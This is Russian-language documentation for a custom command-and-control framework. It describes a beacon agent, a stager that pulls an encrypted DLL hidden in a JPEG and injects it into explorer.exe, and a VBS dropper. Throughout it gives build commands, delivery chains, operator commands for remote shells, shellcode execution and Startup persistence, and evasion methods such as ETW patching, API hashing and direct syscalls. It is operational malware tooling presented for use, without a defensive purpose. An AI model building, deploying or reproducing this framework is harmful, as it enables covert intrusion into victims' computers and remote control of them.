# C2 Realese — документация

Полный обзор проекта: как устроен, как собрать и как пользоваться.

---

## 1. Состав проекта

```
realese/
├── server2/            C2 сервер (Go): консоль оператора + HTTPS listener + SQLite
├── beacon/             агент (C++) — собирается в EXE и reflective DLL
├── loader/
│   ├── exe_stager/     стейджер bghelper.exe (C++): тянет DLL с C2 и инжектит
│   ├── dropper/        дроппер script.vbs (Python/PowerShell/VBS)
│   └── reflective/     reflective DLL-загрузчик (Stephen Fewer) + сборка
└── server/             старый Flask-сервер (не используется)
```

Агент изначально доставляется на цель через **дроппер** или **стейджер**, затем
работает как beacon: ходит на C2 за задачами и присылает результаты.

Весь трафик тела — **AES-256-CBC**, транспорт — **HTTPS (TLS)**.

---

## 2. server2 — C2 сервер

### 2.1. Запуск

```bash
cd server2/cmd
go build -o server2 ./...      # или: go run .
./server2                      # запускается консоль C2
```

Флаги:
```
-global-task '<json>'   глобальная задача всем агентам (в т.ч. новым), раз на агента
```

Файлы рядом с `server2`: `c2.db` (SQLite), `cert.pem` / `key.pem` (для HTTPS listena).

### 2.2. Listener'ы

Сервер сам по себе — это только консоль. Чтобы агенты могли подключаться, нужен
**listener** (HTTP/HTTPS на host:port).

```
listener list                                  показать все
listener create <name> <host> <port> <https|http> [cert] [key]
listener start <id>                            поднять
listener stop <id>
listener delete <id>
listener info <id>
```

Пример (HTTPS на 8443, сертификаты уже есть):
```
listener create main 192.168.0.104 8443 https cert.pem key.pem
listener start <id>
```

> Если listener `stopped` — агент стучится в пустоту, коллбэка не будет.
> Проверка: `ss -ltn | grep 8443` — порт должен слушаться.

### 2.3. Эндпоинты (внутри listener'а)

| Метод | Путь | Назначение |
|---|---|---|
| POST | `/register` | регистрация агента |
| POST | `/beacon` | агент забирает задачи |
| POST | `/result` | агент присылает вывод |
| GET | `/img/logo.jpg` | стейджинг-картинка с payload |
| GET | `/test.jpg` | алиас стейджинга |

### 2.4. Агенты

```
list                     список агентов (ID, IP, host, user, admin, версия, last seen)
results <id>             сохранённые результаты агента
```

`id` можно указывать префиксом (напр. `1ef17111`).

### 2.5. Задачи агенту

```
task <id> shell start                 запустить cmd.exe-шелл
task <id> shell exec <command>        выполнить команду в шелле
task <id> shell read                  прочитать накопленный вывод
task <id> shell stop                  остановить шелл
task <id> shellcode <file>            выполнить файл (из папки shellcode/, AES)
task <id> url <image_url>             скачать картинку по URL и инжектнуть payload
task <id> exit                        завершить агента
```

### 2.6. Интерактивный shell

```
shell <id>
```
Переводит консоль в режим shell: каждая введённая строка уходит как команда,
вывод стримится в терминал. Ввод блокируется, пока предыдущая команда не
завершилась (детект промпта `__EOL__>`). Выход — `exit`.

### 2.7. Закрепление (persistence)

```
persist <id> <exe_path>
```
Через PowerShell агента создаёт ярлык `.lnk` на указанный файл в Startup
пользователя. Сработает при следующем логине.

То же самое есть в веб-консоли: выберите агента → блок **Persistence (Startup)**
→ укажите путь к exe → **В Startup**. API:
`POST /api/agents/<id>/task` с `{"type":"persist","path":"C:\\Windows\\Temp\\agent.exe"}`.

### 2.8. Глобальные задачи

```
global add <json>     разослать задачу всем агентам (и новым), один раз на агента
global list
global clear
```
Пример:
```
global add {"shell":{"action":"exec","data":"whoami"}}
```

### 2.9. Стейдж через картинку (без дроппера)

```
stage info                 статус (cover/payload/output/endpoint)
stage payload <file>       задать payload (agent.dll) + пересобрать картинку
stage cover <file>         задать cover-изображение (JPEG)
stage build                пересобрать вручную
stage deploy <id>          поставить агенту stage_url на /img/logo.jpg
```
Сервер собирает картинку `cover + <<PAYLOAD>> + base64(JSON{key,iv,blob})`.
Её скачивает `exe_stager`/`bghelper.exe`, расшифровывает и инжектит DLL.

### 2.10. Сборка бинарей из консоли

```
build agent <host> <port> [dll|exe|both]        собрать агент (по умолчанию оба)
build stager <host> <port> [out] [path] [target] собрать bghelper.exe
build image [payload]                           собрать staging image (test.jpg)
build dropper <stager|beacon> <host> <port> <payload> [shellcode]
```
См. раздел «Сборка» ниже.

### 2.11. Прочее

```
help          справка
clear         очистить экран
clearDB       очистить БД (агенты + задачи)
exit          выход
```

---

## 3. beacon — агент

### 3.1. Как работает

```
старт → mutex (single-instance) → etw patch → GetAgentConfig
      → RegisterAgent (POST /register)
      → BeaconLoop: POST /beacon каждые ~10с (+jitter, backoff при ошибках)
                    получает {tasks:[...]} и исполняет их
                    вывод шлёт на /result
```

- **ID агента** — детерминированный UUIDv5 от `MachineGuid + username`
  (`core/AgentId.cpp`). На одной машине/пользователе всегда один и тот же →
  при закреплении коллбэк не теряется.
- **Обфускация строк** — `AY_OBFUSCATE` (compile-time XOR).
- **Резолв API** — по djb2-хэшам из PEB (`api_resolver/`), прямых импортов нет.
- **Syscalls** — свои стабы `sys/Syscalls.asm` + `s_Nt*` обёртки.

### 3.2. Возможности

- `shell` — интерактивный `cmd.exe` через пайпы.
- `shellcode` / `stage_url` — инъекция payload (reflective / remote).
- отчёты `info` (host, user, admin, версия Windows).

### 3.3. Режимы сборки

| Файл | Что получается |
|---|---|
| `agent.exe` | standalone beacon (console EXE) |
| `agent.dll` | reflective DLL (инжектится в процесс) |

---

## 4. Сборка

### 4.0. Единый helper (`build.py`)

В корне репозитория есть `build.py` — каждая часть собирается отдельной
командой:

```bash
# 1) Агент: только reflective DLL, только EXE или оба
python3 build.py agent --host 192.168.0.104 --port 8443 --target dll
python3 build.py agent --host 192.168.0.104 --port 8443 --target exe
python3 build.py agent --host 192.168.0.104 --port 8443 --target both

# 2) Стейджер (bghelper.exe)
python3 build.py stager --host 192.168.0.104 --port 8443 \
    --path /img/logo.jpg --target explorer.exe --out bghelper.exe

# 3) Staging image: payload -> AES-CBC -> JPEG с маркером <<PAYLOAD>>
python3 build.py image --payload agent.dll
# или свой файл / свой cover / свой output:
python3 build.py image --payload beacon/builds/agents/agent.dll \
    --cover server/cmd/staging/cover.jpg --out /tmp/stage.jpg

# Всё сразу: agent.dll+agent.exe, bghelper.exe, image из agent.dll
python3 build.py all --host 192.168.0.104 --port 8443
```

По умолчанию `build.py image` обновляет `server/cmd/staging/payload.bin`,
`cover.jpg` и `test.jpg` (сервер сразу отдаёт новый `/img/logo.jpg`). Если
указан только `--out`, файл пишется в указанное место, staging не трогается.
Для сборки image нужен Python-пакет `cryptography` (или `pycryptodome`).

**Важно:** в image для `bghelper.exe` кладётся именно `agent.dll` (или другой
DLL/shellcode payload), а не сам `bghelper.exe`. `bghelper.exe` — отдельный
стейджер, который запускается на цели, скачивает image и инжектит оттуда DLL.

В веб-консоли на вкладке **Build** теперь три независимых блока:
1. **Агент** — выбор `dll` / `exe` / `both` и скачивание результата.
2. **Стейджер** — параметры `bghelper.exe` и скачивание.
3. **Staging image** — выбор источника payload (`agent.dll`, `agent.exe`,
   текущий `payload.bin` или загрузка своего файла), сборка и скачивание
   `test.jpg`.

API:
- `POST /api/build/agent` (`{host, port, target}`) и
  `GET /api/build/agent/file?name=agent.dll`
- `POST /api/build/stager` и `GET /api/build/stager/file?name=bghelper.exe`
- `POST /api/build/image` (`{payload}`) и `GET /api/stage/file?name=output`
- `GET /api/build/job?id=<job_id>` — статус и живой вывод сборки

По умолчанию `POST /api/build/{agent,stager,image}` запускает сборку в фоне и
сразу возвращает `{"ok":true,"job_id":"...","status":"running"}`; веб-консоль
опрашивает `/api/build/job` и показывает вывод по мере сборки. Для старых
скриптов можно добавить `?sync=1`, чтобы дождаться результата в одном запросе.

### 4.1. Агент

**Общая точка входа** — `beacon/build_agent.py <host> <port> [--target dll|exe|both]`:
1. генерит `beacon/core/AgentConfig.h` (IP/порт C2), обфусцированные;
2. собирает выбранные цели (`agent.dll`, `agent.exe` или оба).

Где собирать:

- **Windows** — `test_build.bat` + `build_reflective.bat` (MSVC + MASM).
- **Linux, есть xwin** — `build_linux.py` (clang-cl + lld-link + llvm-ml + xwin SDK).
- **Linux, без xwin, есть Docker** — `build_agent.py` сам запустит образ `c2-builder`.

Прямые команды:
```bash
# конфиг + сборка (авто-выбор Windows/Linux/Docker)
python3 beacon/build_agent.py 192.168.0.104 8443
python3 beacon/build_agent.py 192.168.0.104 8443 --target dll

# только конфиг
python3 beacon/build_config.py --host 192.168.0.104 --port 8443

# Linux-кросс-сборка напрямую (нужен xwin sysroot)
XWIN_DIR=/opt/xwin python3 beacon/build_linux.py --target dll --name agent
XWIN_DIR=/opt/xwin python3 beacon/build_linux.py --target exe --name agent
```
Результат: `beacon/builds/agents/agent.dll`, `agent.exe`.

**Docker-билдер** (Linux без xwin):
```bash
cd beacon/docker
sudo ./build.sh            # соберёт образ c2-builder и agents (dll+exe)
```
Образ: `debian:bookworm-slim` + clang/lld/llvm + xwin (Windows SDK/CRT) + case-shim.
После сборки можно просто `C2> build agent <host> <port>` — консоль сама вызовет
Docker, если локального xwin нет.

### 4.2. Дроппер (`script.vbs`)

`loader/dropper/build_dropper.py`:
```bash
# beacon-режим: donut(agent.exe) → XOR → script.vbs
python3 loader/dropper/build_dropper.py --mode beacon \
    --payload beacon/builds/agents/agent.exe \
    --host 192.168.0.104 --port 8889

# если payload уже готовый шеллкод (donut не нужен)
python3 loader/dropper/build_dropper.py --mode beacon --shellcode \
    --payload shellcode.bin --host 192.168.0.104 --port 8889

# stager-режим: bghelper.exe → за ним beacon.dll с сервера
python3 loader/dropper/build_dropper.py --mode stager \
    --payload loader/exe_stager/builds/bghelper.exe \
    --host 192.168.0.104 --port 8889
```
Результат:
- `loader/dropper/script.vbs` — доставщик;
- `loader/dropper/payload.bin` — зашифрованный payload для раздачи.

Параметры:
```
--mode stager|beacon   режим
--payload <file>       EXE/DLL (donut) или готовый shellcode (с --shellcode)
--shellcode            payload уже шеллкод (donut пропускается)
--host --port          откуда дроппер качает payload.bin
--dl-path              путь на сервере (по умолчанию /payload.bin)
--serve-dir            куда положить зашифрованный payload.bin
--out                  имя vbs (по умолчанию script.vbs)
--no-xor               не шифровать (payload в открытом виде)
```

### 4.3. Стейджер (`bghelper.exe`)

```bash
# Windows (debug_build.bat) или Linux (build_linux.py, нужен xwin):
python3 loader/exe_stager/build.py --host 192.168.0.104 --port 8443 \
    --path /img/logo.jpg --target explorer.exe
# или через единый helper:
python3 build.py stager --host 192.168.0.104 --port 8443
# → loader/exe_stager/builds/bghelper.exe
```
`bghelper` качает `/img/logo.jpg`, расшифровывает DLL, инжектит в `explorer.exe`.

Также стейджер можно собрать из веб-консоли: вкладка **Build** → блок
**2. Стейджер** (host/port берутся из блока «Параметры C2», задаются stage path,
target process и имя выходного файла; после сборки доступна кнопка скачивания).
API: `POST /api/build/stager` и `GET /api/build/stager/file?name=bghelper.exe`.

### 4.4. Staging image (`test.jpg`)

Сборка картинки из payload без запуска сервера:

```bash
python3 build.py image --payload agent.dll
# payload.bin + cover.jpg + test.jpg обновятся в server/cmd/staging
python3 build.py image --payload beacon/builds/agents/agent.dll --out /tmp/stage.jpg
```

Из консоли сервера:
```
C2> build image beacon/builds/agents/agent.dll
# эквивалент:
C2> stage payload beacon/builds/agents/agent.dll
C2> stage build
```

Формат: `cover.jpg + <<PAYLOAD>> + base64(JSON{key,iv,blob})`, где `blob` —
AES-256-CBC (PKCS7) от payload, `key`/`iv` — случайные. Именно этот формат
ожидает `bghelper.exe` (`ExtractShellCode`).

---

## 5. Типовые сценарии

### 5.1. Поднять C2
```
cd server2/cmd && ./server2
C2> listener list
C2> listener start <id>        # пока статус не станет active
```
Проверить: порт слушается (`ss -ltn | grep <port>`).

### 5.2. Собрать и доставить агент (dropper, beacon-режим)
```
C2> build agent 192.168.0.104 8443
C2> build dropper beacon 192.168.0.104 8889 beacon/builds/agents/agent.exe
```
Раздать `payload.bin` по `http://192.168.0.104:8889/payload.bin`:
```bash
cd loader/dropper && python3 -m http.server 8889 --bind 192.168.0.104
```
Запустить `script.vbs` на цели.

Цепочка: `script.vbs → PS(в памяти) → persist → Python с python.org → payload.bin
(http) → XOR-decrypt → shellcode(agent) → register/beacon на 8443`.

### 5.3. Доставить агент через стейджинг (без дроппера)
```
C2> build agent 192.168.0.104 8443 dll
C2> build stager 192.168.0.104 8443
C2> build image beacon/builds/agents/agent.dll
# раздать картинку: запустить bghelper.exe на цели, либо
C2> stage deploy <agent_id>     # если агент уже есть
```
Или вручную: положить `bghelper.exe` на цель и запустить — он сам скачает
`/img/logo.jpg` с C2 и инжектит DLL. В веб-консоли то же самое делается
по шагам на вкладке **Build** (блоки 1 → 2 → 3).

### 5.4. Управление после коллбэка
```
C2> list
C2> shell <id>                              # интерактивный cmd
C2> persist <id> C:\Windows\Temp\agent.exe  # закреп в Startup
C2> global add {"shell":{"action":"exec","data":"whoami"}}
```

---

## 6. Параметры сборки (сводка)

| Что | Где задаётся | Параметры |
|---|---|---|
| IP/порт агента (C2) | `build agent <host> <port>` → `AgentConfig.h` | `LHOST`, `LPORT` |
| Что собирать у агента | `--target dll|exe|both` | `agent.dll`, `agent.exe` |
| Откуда дроппер качает payload | `build dropper ... <host> <port>` | URL `http://host:port/payload.bin` |
| Откуда bghelper качает DLL | `exe_stager/build.py --host --port --path` | staging URL |
| Payload для staging image | `build.py image --payload <file>` | AES-CBC + marker `<<PAYLOAD>>` |
| Стейдж-эндпоинт на сервере | константа `/img/logo.jpg` | `stage.Handler` |

---

## 7. Диагностика

- **Нет коллбэка:**
  1. listener в статусе `active`? (`listener list`, `ss -ltn`).
  2. агент в БД? (`list`).
  3. На цели: лог `ps.log` рядом с `script.vbs` (этапы PS) и
     `C:\Users\Public\dropper.log` (этапы Python).
  4. Firewall/сеть: цель должна достучаться до `<host>:<port>` (C2) и
     `<host>:8889` (раздача payload для дроппера).
- **Агент есть, но не отвечает:** проверь `results <id>`, задержку сети,
  не убит ли процесс (beacon живёт в explorer.exe при reflective-инъекции).
- **Коллбэк «раз в 0.5с»:** запущено несколько экземпляров агента → перезапусти
  explorer.exe / перелогинься; агент имеет mutex single-instance.

---

## 8. Требования окружения

- **server2:** Go + CGO (SQLite `github.com/mattn/go-sqlite3`), Python3 (для команд `build`).
- **Агент/стейджер:** MSVC + MASM (Windows) **или** clang-cl + lld-link + llvm-ml + xwin (Linux).
- **Дроппер:** Python3 + `donut` (для режима из EXE).
- **Docker (опционально):** образ `c2-builder` для кросс-сборки агента на Linux.

---

## 9. Замечания

- `server/` (Flask) — устаревший, не использовать.
- Строки в агенте/стейджере обфусцированы `AY_OBFUSCATE`; комментарии в коде убраны.
- Детерминированный ID агента: если Windows переустановят — будет новый ID.
- `payload.bin` для дроппера по умолчанию раздаётся по **HTTP** (не HTTPS) —
  учитывай при использовании через интернет.
